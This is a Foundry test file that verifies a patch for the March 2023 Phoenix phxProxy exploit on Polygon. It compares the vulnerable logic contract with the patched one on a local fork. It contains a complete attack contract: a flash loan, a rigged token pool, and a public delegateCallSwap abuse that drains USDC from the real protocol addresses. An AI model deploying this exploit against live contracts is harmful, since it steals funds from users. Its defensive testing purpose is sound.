// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;

import "forge-std/Test.sol";
import "./../interface.sol";
import {SHITCOIN} from "./Phoenix_exp.sol";

// Patch verification for the Phoenix phxProxy (Polygon, Mar 2023) drain.
//
// The fix (patch/fix.diff): leveragedPool.delegateCallSwap(bytes) changes from `public`
// to `internal`. The pool's own swap helpers (_swap, _sellSwap2, swapRebalance) still use
// it with calldata they build themselves; outside callers can no longer reach it. The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the logic contract behind phxProxy.
//
// Run offline: _shared/run_poc.sh 2023-03-Phoenix_exp --match-path test/Phoenix_patch.sol -vv

interface IPhxLeveragedPool {
    function buyLeverage(uint256 amount, uint256 minAmount, uint256 deadLine, bytes calldata data) external;
    function sellLeverage(uint256 amount, uint256 minAmount, uint256 deadLine, bytes calldata data) external;
    function delegateCallSwap(bytes memory data) external;
    function getLeverageInfo() external view returns (address, address, address, uint256, uint256);
}

interface ILeverageToken {
    function getTimeLimitation(address account) external view returns (uint256);
}

IERC20 constant USDC_T = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
IERC20 constant WETH_T = IERC20(0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619);
IPhxLeveragedPool constant PHX_PROXY = IPhxLeveragedPool(0x65BaF1DC6fA0C7E459A36E2E310836B396D1B1de);
address constant PHX_LOGIC = 0x6d68bEB09ea7e76d561EA8C4Aac34A6611dd9821; // leveragedPool behind phxProxy
address constant MONEY_POOL = 0xd0289082cf4c5c2ba448B4B9c67232729aa75EfA; // Phoenix USDC stake pool
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff);
address constant DODO = 0x1093ceD81987Bf532c2b7907B2A8525cd0C17295;

/// The DeFiHackLabs attack from test/Phoenix_exp.sol (testExploit + DPPFlashLoanCall),
/// moved into its own contract so it can run against both versions.
contract PhoenixAttacker {
    SHITCOIN public myToken;

    function run() external {
        myToken = new SHITCOIN();
        myToken.mint(1_500_000 * 1e18);
        myToken.approve(address(ROUTER), type(uint256).max);
        WETH_T.approve(address(ROUTER), type(uint256).max);
        ROUTER.addLiquidity(address(myToken), address(WETH_T), 7 * 1e15, 7 * 1e15, 0, 0, address(this), block.timestamp);

        DVM(DODO).flashLoan(0, 8000 * 1e6, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        USDC_T.approve(address(PHX_PROXY), type(uint256).max);
        PHX_PROXY.buyLeverage(8000 * 1e6, 0, block.timestamp, new bytes(0));
        uint256 swapAmount = WETH_T.balanceOf(address(PHX_PROXY));
        bytes memory swapData =
            abi.encodeWithSelector(0xa9678a18, address(ROUTER), address(WETH_T), address(myToken), swapAmount);
        PHX_PROXY.delegateCallSwap(swapData); // WETH swap to MYTOKEN

        address[] memory path = new address[](3);
        path[0] = address(myToken);
        path[1] = address(WETH_T);
        path[2] = address(USDC_T);
        ROUTER.swapExactTokensForTokens(1_000_000 * 1e18, 0, path, address(this), block.timestamp);

        USDC_T.transfer(DODO, 8000 * 1e6);
    }
}

contract PhoenixPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x6d68beb09ea7e76d561ea8c4aac34a6611dd9821.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 40_066_946);
        vm.label(address(USDC_T), "USDC");
        vm.label(address(WETH_T), "WETH");
        vm.label(address(PHX_PROXY), "phxProxy");
        vm.label(PHX_LOGIC, "leveragedPool");
        vm.label(MONEY_POOL, "PhoenixMoneyPool");
        vm.label(address(ROUTER), "Router");
        vm.label(DODO, "dodo");
    }

    function _applyPatch() internal {
        vm.etch(PHX_LOGIC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (PhoenixAttacker attacker) {
        // CREATE2: the dumped fork state already has code at this test contract's first CREATE address.
        attacker = new PhoenixAttacker{salt: bytes32(uint256(0x9a7c4))}();
        deal(address(WETH_T), address(attacker), 7 * 1e15); // the PoC's deal() seed
    }

    /// Control: the unpatched logic lets anyone route the proxy's WETH into a rigged pool.
    function test_vulnerable_exploitDrainsMoneyPool() public {
        uint256 poolBefore = USDC_T.balanceOf(MONEY_POOL);
        PhoenixAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = USDC_T.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", profit, 6);
        emit log_named_decimal_uint("vulnerable: money pool USDC lost", poolBefore - USDC_T.balanceOf(MONEY_POOL), 6);
        emit log_named_decimal_uint("vulnerable: proxy WETH left", WETH_T.balanceOf(address(PHX_PROXY)), 18);
        assertGt(profit, 10_000 * 1e6, "vulnerable pool should be drained");
    }

    /// The patched logic: the same attack reverts and nothing leaves the proxy or the money pool.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = USDC_T.balanceOf(MONEY_POOL);
        uint256 proxyWethBefore = WETH_T.balanceOf(address(PHX_PROXY));
        uint256 proxyUsdcBefore = USDC_T.balanceOf(address(PHX_PROXY));
        PhoenixAttacker attacker = _newAttacker();

        vm.expectRevert("ERC20: transfer amount exceeds balance");
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDC", USDC_T.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: money pool USDC", USDC_T.balanceOf(MONEY_POOL), 6);
        assertEq(USDC_T.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(USDC_T.balanceOf(MONEY_POOL), poolBefore, "money pool keeps its USDC");
        assertEq(WETH_T.balanceOf(address(PHX_PROXY)), proxyWethBefore, "proxy keeps its WETH");
        assertEq(USDC_T.balanceOf(address(PHX_PROXY)), proxyUsdcBefore, "proxy keeps its USDC");
    }

    /// Without the rest of the attack: a direct delegateCallSwap call moves nothing.
    function test_patched_delegateCallSwapNotCallable() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(address(USDC_T), user, 1000 * 1e6);
        vm.startPrank(user);
        USDC_T.approve(address(PHX_PROXY), type(uint256).max);
        PHX_PROXY.buyLeverage(1000 * 1e6, 0, block.timestamp, new bytes(0));
        uint256 proxyWeth = WETH_T.balanceOf(address(PHX_PROXY));
        assertGt(proxyWeth, 0, "proxy holds the bought WETH");
        bytes memory swapData =
            abi.encodeWithSelector(0xa9678a18, address(ROUTER), address(WETH_T), address(USDC_T), proxyWeth);
        // No public function has this selector any more; the call lands in the pool's empty
        // payable fallback and does nothing.
        PHX_PROXY.delegateCallSwap(swapData);
        vm.stopPrank();
        assertEq(WETH_T.balanceOf(address(PHX_PROXY)), proxyWeth, "proxy WETH untouched");
    }

    /// The internal swap path still works: an honest user opens and closes a leveraged position.
    function test_patched_buyAndSellLeverageStillWork() public {
        _applyPatch();
        (,, address levToken,,) = PHX_PROXY.getLeverageInfo();
        address user = makeAddr("user");
        deal(address(USDC_T), user, 1000 * 1e6);

        // The offline snapshot (anvil_state.json) only holds storage the original PoC touched.
        // sellLeverage() repays the money pool via USDC.transferFrom(proxy), so restore the
        // proxy's USDC allowance to the money pool to its on-chain value at block 40,066,946
        // (USDC.allowance(phxProxy, moneyPool) via eth_call; set by setStakePool()).
        vm.prank(address(PHX_PROXY));
        USDC_T.approve(MONEY_POOL, 0xffffffffffffffffffffffffffffffffffffffffffffffffffffffadfc52a7c6);

        vm.startPrank(user);
        USDC_T.approve(address(PHX_PROXY), type(uint256).max);
        uint256 wethBefore = WETH_T.balanceOf(address(PHX_PROXY));
        PHX_PROXY.buyLeverage(1000 * 1e6, 0, block.timestamp, new bytes(0));
        uint256 position = IERC20(levToken).balanceOf(user);
        emit log_named_decimal_uint("patched: leverage tokens minted", position, 18);
        emit log_named_decimal_uint("patched: WETH bought into proxy", WETH_T.balanceOf(address(PHX_PROXY)) - wethBefore, 18);
        assertGt(position, 0, "leverage tokens minted");
        assertGt(WETH_T.balanceOf(address(PHX_PROXY)), wethBefore, "buy swapped USDC into WETH");
        assertEq(USDC_T.balanceOf(user), 0);

        // The leverage token only burns once holder time + limitation is strictly in the past.
        uint256 unlock = ILeverageToken(levToken).getTimeLimitation(user);
        emit log_named_uint("patched: holding period (s)", unlock - block.timestamp);
        vm.warp(unlock + 1);
        PHX_PROXY.sellLeverage(position, 0, block.timestamp, new bytes(0));
        vm.stopPrank();
        uint256 back = USDC_T.balanceOf(user);
        emit log_named_decimal_uint("patched: USDC back after selling", back, 6);
        assertEq(IERC20(levToken).balanceOf(user), 0, "position closed");
        assertGt(back, 950 * 1e6, "user gets ~their USDC back (fees + swap costs only)");
        assertLt(back, 1000 * 1e6);
    }
}
